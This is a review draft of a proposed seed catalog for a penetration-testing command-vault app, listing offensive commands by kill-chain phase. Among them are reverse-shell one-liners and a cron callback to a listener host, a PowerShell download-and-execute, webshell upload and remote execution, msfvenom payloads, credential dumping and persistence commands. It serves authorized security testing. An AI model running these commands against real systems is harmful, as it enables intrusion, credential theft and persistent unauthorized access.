# CMDvault — proposed command catalog (review)

This document lists commands to **add to** the current seed set (5 sample commands in `lib/db.ts`) and whatever you already have in your vault. Nothing here is imported until you approve.

**How to review:** comment on whole sections to drop, rename tags, or fix placeholders. After sign-off, these become seed data (`lib/seed-commands.ts`) plus expanded tags/placeholders on fresh DBs (and an optional one-time import script for existing DBs).

**Counts (proposed):** ~**198** commands · **32** tags · **28** placeholders · **12** multi-step workflows

---

## Placeholder convention

Use `{{name}}` in commands. Proposed library (existing in bold):

| Placeholder | Example / meaning |
|-------------|-------------------|
| **target** | IP or hostname |
| **ip** | IP address |
| **port** | TCP/UDP port |
| **url** | Full URL |
| **wordlist** | Path to wordlist file |
| domain | AD DNS name (`corp.local`) |
| dc | Domain controller host |
| user | Username |
| password | Password (or `-` for empty) |
| hash | NTLM hash (`LM:NT` or `:NT`) |
| creds | `user:password` or file via `-H @file` |
| interface | Network interface (`eth0`, `tun0`) |
| lhost | Attacker/listener IP |
| lport | Listener port |
| rhost | Remote host (alias clarity) |
| rport | Remote port |
| share | SMB share name |
| path | Remote or local path |
| file | Single file path |
| outfile | Output file path |
| subnet | CIDR (`10.10.10.0/24`) |
| dns_server | DNS server IP |
| cert | Client cert (.pem / .pfx) |
| keytab | Kerberos keytab path |
| ticket | `.ccache` / `.kirbi` path |
| proxy | `http://127.0.0.1:8080` |
| cookie | Session cookie string |
| hash_file | File of hashes |
| userlist | Username list file |
| webshell | URL to webshell |

---

## Proposed tags

**Kill-chain (phase)** — drives vault grouping via `classifyPhase()`:

- Reconnaissance, Enumeration, Exploitation, Privilege Escalation, Lateral Movement, Persistence, Utility

**Platform / context** (non-phase; multiple allowed):

- Linux, Windows, macOS, Active Directory, Web, API, Network, Cloud, Kubernetes, Database, SMB, LDAP, Kerberos, SSH, WinRM, Docker

**Technique** (optional, for search):

- Brute Force, Password Spray, Credential Dumping, ACL Abuse, Certificate Abuse, Tunneling, File Transfer, Reverse Shell, OSINT, Fuzzing, Sniffing

---

## Reconnaissance (~32)

| Name | Command | Description | Tags |
|------|---------|-------------|------|
| Nmap quick scan | `nmap -Pn -sC -sV {{target}}` | Fast script + version on common ports | Reconnaissance, Network |
| Nmap full TCP | `nmap -Pn -sS -p- {{target}}` | All TCP ports (syn scan) | Reconnaissance, Network |
| Nmap UDP top | `nmap -Pn -sU --top-ports 100 {{target}}` | Top UDP ports | Reconnaissance, Network |
| Masscan subnet | `masscan {{subnet}} -p1-65535 --rate 1000` | Fast wide port discovery | Reconnaissance, Network |
| RustScan + nmap | `rustscan -a {{target}} -- -sC -sV` | Quick open ports then nmap scripts | Reconnaissance, Network |
| Subfinder passive | `subfinder -d {{domain}} -silent` | Passive subdomains | Reconnaissance, OSINT |
| Amass enum | `amass enum -passive -d {{domain}}` | Passive subdomain enum | Reconnaissance, OSINT |
| Assetfinder | `assetfinder --subs-only {{domain}}` | Subdomain discovery | Reconnaissance, OSINT |
| DNSx bruteforce | `dnsx -d {{domain}} -w {{wordlist}} -resp` | DNS brute subdomains | Reconnaissance, Network |
| ShuffleDNS | `shuffleDNS -d {{domain}} -w {{wordlist}} -r {{dns_server}}` | Mass DNS resolution | Reconnaissance, Network |
| httpx probe | `cat hosts.txt \| httpx -silent -status-code -title -tech-detect` | Live HTTP services from list | Reconnaissance, Web |
| Katana crawl | `katana -u {{url}} -jc -kf all -c 50` | JS-aware crawl | Reconnaissance, Web |
| Gospider | `gospider -s {{url}} -d 2 -w -r` | Fast spider | Reconnaissance, Web |
| Hakrawler | `echo {{url}} \| hakrawler -depth 2 -plain` | Simple crawler | Reconnaissance, Web |
| GAU URLs | `gau {{domain}} \| uro` | Historical URLs (Wayback, etc.) | Reconnaissance, OSINT, Web |
| Waybackurls | `waybackurls {{domain}}` | Wayback URL dump | Reconnaissance, OSINT |
| ASN lookup amass | `amass intel -asn {{target}}` | ASN / netblock intel | Reconnaissance, OSINT |
| WHOIS | `whois {{domain}}` | Registrar / contacts | Reconnaissance, OSINT |
| Dig any | `dig {{domain}} ANY +noall +answer` | DNS records | Reconnaissance, Network |
| Dig AXFR | `dig axfr @{{dns_server}} {{domain}}` | Zone transfer attempt | Reconnaissance, Network |
| fierce | `fierce --dns-servers {{dns_server}} --domain {{domain}}` | DNS recon | Reconnaissance, Network |
| theHarvester | `theHarvester -d {{domain}} -b all` | Emails, hosts, URLs | Reconnaissance, OSINT |
| Shodan host | `shodan host {{ip}}` | Shodan CLI host view | Reconnaissance, OSINT, Cloud |
| BBOT scan | `bbot -t {{target}} -p subdomain-enum` | Recursive OSINT scanner | Reconnaissance, OSINT |
| Cloud enum | `python3 cloud_enum.py -k {{domain}}` | Cloud asset hints | Reconnaissance, Cloud |
| Netdiscover ARP | `netdiscover -i {{interface}} -r {{subnet}}` | Live hosts on LAN | Reconnaissance, Network |
| ARP-scan | `arp-scan -I {{interface}} {{subnet}}` | ARP sweep | Reconnaissance, Network |
| Nmap banner SMB | `nmap -Pn -p 445 --script smb-os-discovery {{target}}` | OS / domain hint via SMB | Reconnaissance, SMB |
| Nmap NSE vuln light | `nmap -Pn -sV --script vuln {{target}}` | Basic vuln scripts | Reconnaissance, Network |
| TLS scan sslscan | `sslscan {{target}}:{{port}}` | TLS ciphers / cert | Reconnaissance, Web |
| testssl.sh | `testssl.sh {{target}}:{{port}}` | Deep TLS tests | Reconnaissance, Web |
| WhatWeb | `whatweb -a 3 {{url}}` | Web tech fingerprint | Reconnaissance, Web |

---

## Enumeration (~48)

### Network & general

| Name | Command | Description | Tags |
|------|---------|-------------|------|
| Nmap service scripts | `nmap -Pn -sV -sC -p {{port}} {{target}}` | Version + default scripts on one port | Enumeration, Network |
| Nmap script ldap | `nmap -Pn -p 389 --script ldap-rootdse {{target}}` | LDAP root DSE | Enumeration, LDAP |
| Enum4linux-ng full | `enum4linux-ng -A {{target}}` | SMB/LDAP/RPC enum | Enumeration, SMB, Linux |
| SMB client list | `smbclient -L //{{target}} -N` | Null session share list | Enumeration, SMB |
| SMBmap guest | `smbmap -H {{target}}` | Share permissions | Enumeration, SMB |
| RPCclient users | `rpcclient -U "" -N {{target}} -c enumdomusers` | Domain users via RPC | Enumeration, SMB, Active Directory |
| SNMP walk | `snmpwalk -v2c -c public {{target}}` | SNMP enum (change community) | Enumeration, Network |
| Onesixtyone | `onesixtyone -c /usr/share/seclists/Discovery/SNMP/snmp.txt {{target}}` | SNMP community brute | Enumeration, Network |
| IKE scan | `ike-scan {{target}}` | VPN / IKE fingerprints | Enumeration, Network |

### Web

| Name | Command | Description | Tags |
|------|---------|-------------|------|
| Gobuster dir | `gobuster dir -u {{url}} -w {{wordlist}} -t 50` | Directory brute | Enumeration, Web, Fuzzing |
| Feroxbuster | `feroxbuster -u {{url}} -w {{wordlist}} -t 50` | Recursive content discovery | Enumeration, Web, Fuzzing |
| FFuf dir | `ffuf -u {{url}}/FUZZ -w {{wordlist}} -fc 404` | Fast web fuzz | Enumeration, Web, Fuzzing |
| Dirsearch | `dirsearch -u {{url}} -e php,asp,aspx,jsp,html,js` | Multi-extension scan | Enumeration, Web |
| Nikto scan | `nikto -h {{url}}` | Web server issues | Enumeration, Web |
| WPScan passive | `wpscan --url {{url}} --enumerate p,t,u` | WordPress enum | Enumeration, Web |
| Linkfinder | `python linkfinder.py -i {{url}} -o cli` | JS endpoint extraction | Enumeration, Web |
| x8 param discover | `x8 -u {{url}} -w {{wordlist}}` | Hidden parameters | Enumeration, Web, Fuzzing |
| Arjun GET | `arjun -u {{url}}` | HTTP parameter discovery | Enumeration, Web |
| Nuclei tech | `nuclei -u {{url}} -t technologies/` | Tech templates | Enumeration, Web |
| Kiterunner API | `kr scan {{url}} -w routes.kite` | API route brute | Enumeration, API |
| CORS misconfig test | `curl -s -H "Origin: https://evil.com" -I {{url}}` | Reflect Origin in ACAO | Enumeration, Web |

### Active Directory — LDAP / Kerberos

| Name | Command | Description | Tags |
|------|---------|-------------|------|
| ldapsearch anon | `ldapsearch -x -H ldap://{{dc}} -s base namingcontexts` | Naming contexts | Enumeration, LDAP, Active Directory |
| ldapdomaindump | `ldapdomaindump -u '{{domain}}\\{{user}}' -p '{{password}}' {{dc}} -o ldapdump` | Full LDAP dump | Enumeration, LDAP, Active Directory |
| BloodHound ingest | `bloodhound-python -u {{user}} -p '{{password}}' -d {{domain}} -ns {{dc}} -c All --zip` | Collect for BloodHound | Enumeration, Active Directory |
| Kerbrute userenum | `kerbrute userenum -d {{domain}} --dc {{dc}} {{userlist}}` | Kerberos user validation | Enumeration, Kerberos, Active Directory |
| AS-REP roast | `GetNPUsers.py {{domain}}/ -usersfile {{userlist}} -no-pass -dc-ip {{dc}}` | AS-REP hashable users | Enumeration, Kerberos, Active Directory |
| enum_otp | `lookupsid.py {{domain}}/{{user}}:'{{password}}'@{{target}}` | SID brute / names | Enumeration, SMB, Active Directory |

### NetExec / CrackMapExec (`nxc`) — **new section**

| Name | Command | Description | Tags |
|------|---------|-------------|------|
| NXC SMB null login | `nxc smb {{target}} -u '' -p ''` | SMB null session check | Enumeration, SMB, NetExec |
| NXC SMB auth check | `nxc smb {{target}} -u '{{user}}' -p '{{password}}'` | Validate creds over SMB | Enumeration, SMB, NetExec |
| NXC SMB password spray | `nxc smb {{target}} -u {{userlist}} -p '{{password}}' --continue-on-success` | Password spray | Enumeration, Brute Force, NetExec, Active Directory |
| NXC SMB user enum | `nxc smb {{target}} --users` | Domain users via SMB | Enumeration, SMB, NetExec, Active Directory |
| NXC SMB groups | `nxc smb {{target}} -u '{{user}}' -p '{{password}}' --groups` | Domain groups | Enumeration, NetExec, Active Directory |
| NXC SMB shares | `nxc smb {{target}} -u '{{user}}' -p '{{password}}' --shares` | Share listing | Enumeration, SMB, NetExec |
| NXC SMB spider | `nxc smb {{target}} -u '{{user}}' -p '{{password}}' -M spider_plus` | Spider readable shares | Enumeration, SMB, NetExec |
| NXC SMB sessions | `nxc smb {{target}} -u '{{user}}' -p '{{password}}' --sessions` | Logged-on sessions | Enumeration, NetExec, Active Directory |
| NXC SMB loggedon | `nxc smb {{target}} -u '{{user}}' -p '{{password}}' --loggedon-users` | Logged-on users | Enumeration, NetExec, Active Directory |
| NXC SMB LSA dump | `nxc smb {{target}} -u '{{user}}' -p '{{password}}' --lsa` | LSA secrets (admin) | Enumeration, Credential Dumping, NetExec |
| NXC SMB SAM dump | `nxc smb {{target}} -u '{{user}}' -p '{{password}}' --sam` | Local SAM (admin) | Enumeration, Credential Dumping, NetExec |
| NXC SMB DPAPI | `nxc smb {{target}} -u '{{user}}' -p '{{password}}' --dpapi` | DPAPI loot | Enumeration, NetExec, Windows |
| NXC SMB pass policy | `nxc smb {{target}} -u '{{user}}' -p '{{password}}' --pass-pol` | Password policy | Enumeration, Active Directory, NetExec |
| NXC SMB RID brute | `nxc smb {{target}} -u '{{user}}' -p '{{password}}' --rid-brute` | RID cycling | Enumeration, NetExec, Active Directory |
| NXC LDAP users | `nxc ldap {{dc}} -u '{{user}}' -p '{{password}}' --users` | LDAP user enum | Enumeration, LDAP, NetExec, Active Directory |
| NXC LDAP groups | `nxc ldap {{dc}} -u '{{user}}' -p '{{password}}' --groups` | LDAP groups | Enumeration, LDAP, NetExec |
| NXC LDAP AS-REP | `nxc ldap {{dc}} -u '{{user}}' -p '{{password}}' --asreproast {{outfile}}` | AS-REP roast via LDAP | Enumeration, Kerberos, NetExec |
| NXC LDAP Kerberoast | `nxc ldap {{dc}} -u '{{user}}' -p '{{password}}' --kerberoasting {{outfile}}` | Kerberoast to file | Enumeration, Kerberos, NetExec |
| NXC WinRM auth | `nxc winrm {{target}} -u '{{user}}' -p '{{password}}'` | WinRM cred check | Enumeration, WinRM, NetExec |
| NXC MSSQL auth | `nxc mssql {{target}} -u '{{user}}' -p '{{password}}'` | MSSQL login check | Enumeration, Database, NetExec |
| NXC SSH auth | `nxc ssh {{target}} -u '{{user}}' -p '{{password}}'` | SSH cred check | Enumeration, SSH, NetExec |
| NXC RDP auth | `nxc rdp {{target}} -u '{{user}}' -p '{{password}}'` | RDP cred check | Enumeration, Network, NetExec |
| NXC SMB exec whoami | `nxc smb {{target}} -u '{{user}}' -p '{{password}}' -x whoami` | Remote command via SMB | Enumeration, NetExec, Windows |
| NXC WinRM exec | `nxc winrm {{target}} -u '{{user}}' -p '{{password}}' -x whoami` | Remote command via WinRM | Enumeration, WinRM, NetExec |
| NXC WMI exec | `nxc wmi {{target}} -u '{{user}}' -p '{{password}}' -x whoami` | Remote via WMI | Enumeration, NetExec, Windows |
| NXC SCM exec | `nxc smb {{target}} -u '{{user}}' -p '{{password}}' --exec-method smbexec -x whoami` | SCM execution method | Lateral Movement, NetExec, Windows |
| NXC hash pass-the-hash | `nxc smb {{target}} -u '{{user}}' -H {{hash}}` | Pass-the-hash SMB | Lateral Movement, NetExec, Active Directory |
| NXC CME legacy alias | `crackmapexec smb {{target}} -u '{{user}}' -p '{{password}}'` | Same as nxc (old binary name) | Enumeration, NetExec |

### Databases & misc services

| Name | Command | Description | Tags |
|------|---------|-------------|------|
| MySQL enum | `mysql -h {{target}} -u {{user}} -p'{{password}}' -e "SHOW DATABASES;"` | List DBs | Enumeration, Database |
| Redis cli | `redis-cli -h {{target}} INFO` | Unauth Redis check | Enumeration, Database |
| MongoDB noauth | `mongosh --host {{target}} --eval "db.adminCommand('listDatabases')"` | Mongo enum | Enumeration, Database |
| nfs-ls | `showmount -e {{target}}` | NFS exports | Enumeration, Network, Linux |
| kubectl pods | `kubectl --server {{url}} get pods -A` | K8s pod listing (if access) | Enumeration, Kubernetes |

---

## Exploitation (~28)

| Name | Command | Description | Tags |
|------|---------|-------------|------|
| SQLMap GET dbs | `sqlmap -u "{{url}}" --batch --dbs` | Enumerate DBs | Exploitation, Web |
| SQLMap POST | `sqlmap -u "{{url}}" --data="user=1&pass=1" --batch --dbs` | POST SQLi | Exploitation, Web |
| SQLMap dump | `sqlmap -u "{{url}}" -D {{target}} --dump-all --batch` | Dump database | Exploitation, Web, Database |
| Hydra SSH | `hydra -L {{userlist}} -P {{wordlist}} ssh://{{target}} -s {{port}} -t 4` | SSH brute | Exploitation, Brute Force, SSH |
| Hydra RDP | `hydra -L {{userlist}} -P {{wordlist}} rdp://{{target}} -t 4` | RDP brute | Exploitation, Brute Force, Windows |
| Hydra SMB | `hydra -L {{userlist}} -P {{wordlist}} smb://{{target}}` | SMB brute | Exploitation, Brute Force, SMB |
| Hydra HTTP post | `hydra -L {{userlist}} -P {{wordlist}} {{target}} http-post-form "/login:user=^USER^&pass=^PASS^:F=invalid"` | Web form brute | Exploitation, Brute Force, Web |
| Medusa SSH | `medusa -h {{target}} -U {{userlist}} -P {{wordlist}} -M ssh` | SSH brute (medusa) | Exploitation, Brute Force |
| Kerbrute password | `kerbrute passwordspray -d {{domain}} --dc {{dc}} {{userlist}} '{{password}}'` | Domain password spray | Exploitation, Brute Force, Kerberos |
| Responder LAN | `responder -I {{interface}} -wrf` | Poison LLMNR/NBT-NS | Exploitation, Network, Credential Dumping |
| john wordlist | `john --wordlist={{wordlist}} {{hash_file}}` | Crack hashes | Exploitation, Brute Force |
| hashcat NT | `hashcat -m 1000 {{hash_file}} {{wordlist}}` | NTLM crack | Exploitation, Brute Force |
| hashcat kerberos | `hashcat -m 18200 {{hash_file}} {{wordlist}}` | Kerberos TGS (kerberoast) | Exploitation, Brute Force, Kerberos |
| searchsploit | `searchsploit {{target}}` | Local exploit DB search | Exploitation, Utility |
| msfvenom win shell | `msfvenom -p windows/x64/shell_reverse_tcp LHOST={{lhost}} LPORT={{lport}} -f exe -o shell.exe` | Windows reverse exe | Exploitation, Reverse Shell, Windows |
| msfvenom lin shell | `msfvenom -p linux/x64/shell_reverse_tcp LHOST={{lhost}} LPORT={{lport}} -f elf -o shell.elf` | Linux reverse elf | Exploitation, Reverse Shell, Linux |
| msfconsole handler | `msfconsole -q -x "use multi/handler; set payload linux/x64/shell_reverse_tcp; set LHOST {{lhost}}; set LPORT {{lport}}; run"` | Catch reverse shell | Exploitation, Reverse Shell |
| Dalfox XSS | `dalfox url {{url}}` | XSS scan | Exploitation, Web |
| Commix | `commix -u "{{url}}" --batch` | Command injection | Exploitation, Web |
| evil-ssdp | `evil-ssdp -i {{interface}}` | SSDP spoof (mitm) | Exploitation, Network |
| mitmproxy | `mitmproxy --listen-port {{port}}` | Interactive HTTP mitm | Exploitation, Web |
| mitmweb | `mitmweb --web-port {{port}}` | Web UI mitm | Exploitation, Web |
| Bettercap net.recon | `bettercap -iface {{interface}} -eval "net.recon on; net.show"` | LAN recon + spoof toolkit | Exploitation, Network |
| ntlmrelayx | `ntlmrelayx.py -tf targets.txt -smb2support` | NTLM relay (impacket) | Exploitation, Active Directory |
| petitpotam coerce | `petitpotam.py -d {{domain}} -u {{user}} -p '{{password}}' {{target}}` | Coerce auth (context-dependent) | Exploitation, Active Directory |
| Coercer | `coercer -u {{user}} -p '{{password}}' -d {{domain}} -t {{target}} -l {{lhost}}` | Multiple coerce methods | Exploitation, Active Directory |
| Lookupsid guest | `lookupsid.py {{domain}}/guest@{{target}}` | SID lookup without creds | Exploitation, SMB |
| Certipy find vulns | `certipy find -u {{user}}@{{domain}} -p '{{password}}' -dc-ip {{dc}} -vulnerable -stdout` | AD CS misconfigs | Exploitation, Certificate Abuse, Active Directory |

---

## Privilege escalation (~26)

### Linux

| Name | Command | Description | Tags |
|------|---------|-------------|------|
| LinPEAS | `linpeas.sh` | Linux privesc enum script | Privilege Escalation, Linux |
| LinPEAS quiet | `linpeas.sh -q` | Less noisy | Privilege Escalation, Linux |
| sudo -l | `sudo -l` | Sudo rights | Privilege Escalation, Linux |
| SUID find | `find / -perm -4000 -type f 2>/dev/null` | SUID binaries | Privilege Escalation, Linux |
| Capabilities | `getcap -r / 2>/dev/null` | File capabilities | Privilege Escalation, Linux |
| Writable /etc/passwd | `grep -v ':x:' /etc/passwd` | Users without password field | Privilege Escalation, Linux |
| pspy | `pspy64 -pf -i 1000` | Process monitor without root | Privilege Escalation, Linux |

### Windows

| Name | Command | Description | Tags |
|------|---------|-------------|------|
| WinPEAS | `winpeas.exe` | Windows privesc enum | Privilege Escalation, Windows |
| whoami /priv | `whoami /priv` | Token privileges | Privilege Escalation, Windows |
| systeminfo | `systeminfo` | Patch level | Privilege Escalation, Windows |
| PowerUp | `powershell -ep bypass -c "IEX(New-Object Net.WebClient).DownloadString('http://{{lhost}}/PowerUp.ps1'); Invoke-AllChecks"` | Misconfig checks | Privilege Escalation, Windows |
| Seatbelt | `Seatbelt.exe -group=all` | Host survey | Privilege Escalation, Windows |
| AccessChk | `accesschk.exe -uwcqv "Authenticated Users" *` | Weak permissions | Privilege Escalation, Windows |

### Active Directory / credentials

| Name | Command | Description | Tags |
|------|---------|-------------|------|
| secretsdump DC | `secretsdump.py {{domain}}/{{user}}:'{{password}}'@{{dc}}` | DCSync / SAM / secrets | Privilege Escalation, Credential Dumping, Active Directory |
| secretsdump PTH | `secretsdump.py -hashes :{{hash}} {{domain}}/{{user}}@{{dc}}` | Pass-the-hash dump | Privilege Escalation, Active Directory |
| reg secrets save | `reg save HKLM\SAM sam.save & reg save HKLM\SYSTEM system.save` | Local SAM offline | Privilege Escalation, Windows, Credential Dumping |
| mimikatz sekurlsa | `mimikatz "sekurlsa::logonpasswords" exit` | Logon passwords (admin) | Privilege Escalation, Credential Dumping, Windows |
| Certipy esc8 | `certipy cert -u {{user}}@{{domain}} -p '{{password}}' -dc-ip {{dc}} -target {{dc}} -template User -ca {{domain}}-CA` | ESC abuse (example) | Privilege Escalation, Certificate Abuse, Active Directory |
| Certipy auth | `certipy auth -pfx admin.pfx -dc-ip {{dc}}` | PF X → TGT | Privilege Escalation, Certificate Abuse, Active Directory |
| BloodyAD add RBCD | `bloodyad --host {{dc}} -d {{domain}} -u {{user}} -p '{{password}}' add rbcd {{target}}'s$' {{user}}` | RBCD abuse | Privilege Escalation, ACL Abuse, Active Directory |
| dacledit write | `dacledit.py -action write -rights DCSync -principal {{user}} -target-dn "DC={{dc}},DC={{domain}}" {{domain}}/{{user}}:'{{password}}'@{{dc}}` | Grant DCSync | Privilege Escalation, ACL Abuse, Active Directory |
| owneredit | `owneredit.py -action write -new-owner {{user}} -target-dn "DC={{dc}},DC={{domain}}" {{domain}}/admin:'{{password}}'@{{dc}}` | Take object ownership | Privilege Escalation, ACL Abuse, Active Directory |
| set-spn | `setspn -T {{domain}} -C -Q */*` | SPN audit | Privilege Escalation, Kerberos, Active Directory |
| PowerView ACL | `powershell -ep bypass -c "Import-Module PowerView; Get-ObjectAcl -SamAccountName {{user}}"` | Inspect ACLs | Privilege Escalation, ACL Abuse, Active Directory |

---

## Lateral movement (~22)

| Name | Command | Description | Tags |
|------|---------|-------------|------|
| psexec.py | `psexec.py {{domain}}/{{user}}:'{{password}}'@{{target}}` | Impacket PsExec shell | Lateral Movement, SMB, Active Directory |
| wmiexec.py | `wmiexec.py {{domain}}/{{user}}:'{{password}}'@{{target}}` | WMI semi-interactive | Lateral Movement, Windows, Active Directory |
| smbexec.py | `smbexec.py {{domain}}/{{user}}:'{{password}}'@{{target}}` | SMB exec | Lateral Movement, SMB, Active Directory |
| atexec.py | `atexec.py {{domain}}/{{user}}:'{{password}}'@{{target}} whoami` | Task scheduler one-shot | Lateral Movement, Windows |
| dcomexec.py | `dcomexec.py {{domain}}/{{user}}:'{{password}}'@{{target}}` | DCOM execution | Lateral Movement, Windows |
| evil-winrm | `evil-winrm -i {{target}} -u {{user}} -p '{{password}}'` | WinRM shell | Lateral Movement, WinRM, Windows |
| evil-winrm hash | `evil-winrm -i {{target}} -u {{user}} -H {{hash}}` | WinRM PtH | Lateral Movement, WinRM |
| SSH pivot | `ssh -D 1080 {{user}}@{{target}}` | Dynamic SOCKS proxy | Lateral Movement, SSH, Tunneling |
| sshuttle | `sshuttle -r {{user}}@{{target}} {{subnet}}` | VPN over SSH | Lateral Movement, Tunneling |
| chisel server | `chisel server -p {{lport}} --reverse` | Reverse pivot listener | Lateral Movement, Tunneling |
| chisel client | `chisel client {{lhost}}:{{lport}} R:1080:socks` | Reverse SOCKS | Lateral Movement, Tunneling |
| ligolo agent | `ligolo-agent -connect {{lhost}}:{{lport}}` | TUN pivot (Kali: `ligolo-agent`; proxy: `ligolo-proxy`) | Lateral Movement, Tunneling |
| socat port fwd | `socat TCP-LISTEN:{{lport}},fork TCP:{{target}}:{{rport}}` | TCP relay | Lateral Movement, Tunneling |
| proxychains | `proxychains4 -f /etc/proxychains.conf {{command}}` | Wrap command via proxy | Lateral Movement, Tunneling |
| getTGT.py | `getTGT.py {{domain}}/{{user}}:'{{password}}' -dc-ip {{dc}}` | Request TGT (.ccache) | Lateral Movement, Kerberos, Active Directory |
| getST.py SPN | `getST.py -spn cifs/{{target}} {{domain}}/{{user}} -hashes :{{hash}} -dc-ip {{dc}}` | Service ticket | Lateral Movement, Kerberos |
| NXC SMB pass-the-hash | `nxc smb {{target}} -u '{{user}}' -H {{hash}} -x whoami` | PtH exec (duplicate intent, lateral) | Lateral Movement, NetExec |
| rdpscreen | `xfreerdp /u:{{user}} /p:'{{password}}' /v:{{target}}` | RDP session | Lateral Movement, Windows |
| Pass the ticket | `export KRB5CCNAME={{ticket}}; psexec.py {{domain}}/{{user}}@{{target}} -k -no-pass` | Use ccache | Lateral Movement, Kerberos |
| CME wmi | `nxc wmi {{target}} -u '{{user}}' -H {{hash}} -x whoami` | PtH via WMI | Lateral Movement, NetExec |
| impacket smbclient | `smbclient.py {{domain}}/{{user}}:'{{password}}'@{{target}}` | Interactive SMB | Lateral Movement, SMB |
| rubeus s4u | `Rubeus.exe s4u /user:{{user}} /rc4:{{hash}} /impersonateuser:admin /msdsspn:cifs/{{target}} /ptt` | S4U2Self abuse | Lateral Movement, Kerberos, Active Directory |

---

## Persistence (~10)

| Name | Command | Description | Tags |
|------|---------|-------------|------|
| Linux cron reverse | `(crontab -l 2>/dev/null; echo "*/5 * * * * bash -i >& /dev/tcp/{{lhost}}/{{lport}} 0>&1") \| crontab -` | Cron callback | Persistence, Linux, Reverse Shell |
| authorized_keys | `echo "ssh-rsa AAAA..." >> ~/.ssh/authorized_keys` | SSH key persist | Persistence, Linux, SSH |
| systemd user service | `systemctl --user enable --now persist.service` | User-level service (after drop unit) | Persistence, Linux |
| Windows schtasks | `schtasks /create /tn "Update" /tr "C:\\Windows\\Temp\\shell.exe" /sc onlogon /ru SYSTEM` | Logon persistence | Persistence, Windows |
| reg run key | `reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Update /t REG_SZ /d C:\Windows\Temp\shell.exe` | Run key | Persistence, Windows |
| WMI subscription | `mofcomp persist.mof` | WMI event subscription | Persistence, Windows |
| Golden ticket note | *Document only — do not seed offensive ticket forgery by default* | — | — |
| NXC SMB add user | `nxc smb {{dc}} -u '{{user}}' -p '{{password}}' -M add-computer -o NAME=backdoor` | Example module use | Persistence, NetExec, Active Directory |
| Webshell upload | `curl -F "file=@shell.php" {{url}}` | Generic upload test | Persistence, Web |
| SharPersist | `SharPersist.exe -t schtask -c "C:\Windows\Temp\shell.exe" -n "Updater" -m add` | Scheduled task tool | Persistence, Windows |

> **Note:** Golden/silver ticket commands omitted from default seed on purpose; can add if you want them in your private vault only.

---

## Utility (~32)

### Listeners & shells

| Name | Command | Description | Tags |
|------|---------|-------------|------|
| nc listener | `nc -lvnp {{lport}}` | Netcat listener | Utility, Reverse Shell |
| nc rev bash | `bash -i >& /dev/tcp/{{lhost}}/{{lport}} 0>&1` | Bash reverse | Utility, Reverse Shell, Linux |
| PowerShell rev | `powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('{{lhost}}',{{lport}});..."` | PS reverse one-liner | Utility, Reverse Shell, Windows |
| mkfifo nc | `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f\|/bin/sh -i 2>&1\|nc {{lhost}} {{lport}} >/tmp/f` | FIFO reverse | Utility, Reverse Shell |
| rlwrap nc | `rlwrap nc -lvnp {{lport}}` | Listener with line editing | Utility |

### File transfer

| Name | Command | Description | Tags |
|------|---------|-------------|------|
| python http server | `python3 -m http.server {{port}}` | Host files | Utility, File Transfer |
| curl download | `curl -o {{outfile}} http://{{lhost}}:{{port}}/{{file}}` | Pull file | Utility, File Transfer |
| wget download | `wget http://{{lhost}}:{{port}}/{{file}} -O {{outfile}}` | Pull file | Utility, File Transfer |
| scp upload | `scp {{file}} {{user}}@{{target}}:{{path}}` | SCP copy | Utility, File Transfer, SSH |
| smbclient put | `smbclient //{{target}}/{{share}} -U '{{user}}' -c 'put {{file}}'` | Upload via SMB | Utility, File Transfer, SMB |
| impacket smbserver | `impacket-smbserver share . -smb2support` | Quick SMB share | Utility, File Transfer |
| certutil download | `certutil -urlcache -split -f http://{{lhost}}/{{file}} {{outfile}}` | Windows download | Utility, File Transfer, Windows |
| bitsadmin | `bitsadmin /transfer job http://{{lhost}}/{{file}} {{outfile}}` | BITS download | Utility, File Transfer, Windows |

### Encoding & conversion

| Name | Command | Description | Tags |
|------|---------|-------------|------|
| base64 encode file | `base64 -w0 {{file}}` | B64 file | Utility |
| base64 decode | `base64 -d {{file}} > {{outfile}}` | Decode | Utility |
| xxd hex | `xxd {{file}}` | Hex dump | Utility |
| msfvenom encoders | `msfvenom -p linux/x64/exec CMD=id -e x64/xor -f elf -o enc.elf` | Encoded payload | Utility, Exploitation |

### Network debugging

| Name | Command | Description | Tags |
|------|---------|-------------|------|
| tcpdump | `tcpdump -i {{interface}} -nn host {{target}}` | Packet capture | Utility, Sniffing |
| tshark follow | `tshark -r capture.pcap -Y "http" -T fields -e http.request.uri` | PCAP HTTP | Utility |
| ss listeners | `ss -tlnp` | Listening ports | Utility, Linux |
| netstat | `netstat -tulpn` | Listening ports (legacy) | Utility, Linux |
| ip route | `ip route` | Routing table | Utility |
| resolvectl | `resolvectl query {{domain}}` | DNS lookup (systemd) | Utility |

### General ops

| Name | Command | Description | Tags |
|------|---------|-------------|------|
| tar extract | `tar -xzf {{file}} -C {{path}}` | Extract archive | Utility |
| find creds grep | `grep -rniE 'password\|passwd\|secret' {{path}} 2>/dev/null` | Grep secrets | Utility |
| strings binary | `strings {{file}} \| less` | Strings in binary | Utility |
| jq pretty | `jq . {{file}}` | JSON format | Utility, API |
| tee output | `{{command}} 2>&1 \| tee {{outfile}}` | Log command output | Utility |
| timeout wrapper | `timeout 30 {{command}}` | Limit runtime | Utility |
| watch repeat | `watch -n 2 '{{command}}'` | Repeat command | Utility |

---

## Multi-step workflows (proposed)

These would be stored as `is_multi_step = 1` with per-step comments.

### 1. Kerberoast → crack → psexec

| Step | Command | Comment |
|------|---------|---------|
| 1 | `nxc ldap {{dc}} -u '{{user}}' -p '{{password}}' --kerberoasting kerb.txt` | Roastable SPNs |
| 2 | `hashcat -m 13100 kerb.txt {{wordlist}}` | Crack TGS (mode varies) |
| 3 | `psexec.py {{domain}}/cracked_user:'password'@{{target}}` | Shell with recovered cred |

### 2. Web foothold → linpeas → sudo

| Step | Command | Comment |
|------|---------|---------|
| 1 | `ffuf -u {{url}}/FUZZ -w {{wordlist}} -fc 404` | Find upload/admin |
| 2 | `curl -F "file=@shell.php" {{url}}/upload.php` | Upload webshell |
| 3 | `curl {{webshell}}?cmd=wget+http://{{lhost}}/linpeas.sh+-O+/tmp/l.sh` | Drop linpeas |
| 4 | `curl {{webshell}}?cmd=bash+/tmp/l.sh` | Run enum |

### 3. Responder → relay → secretsdump

| Step | Command | Comment |
|------|---------|---------|
| 1 | `responder -I {{interface}} -wrf` | Capture hashes |
| 2 | `ntlmrelayx.py -tf smb_targets.txt -smb2support -c whoami` | Relay where signing off |
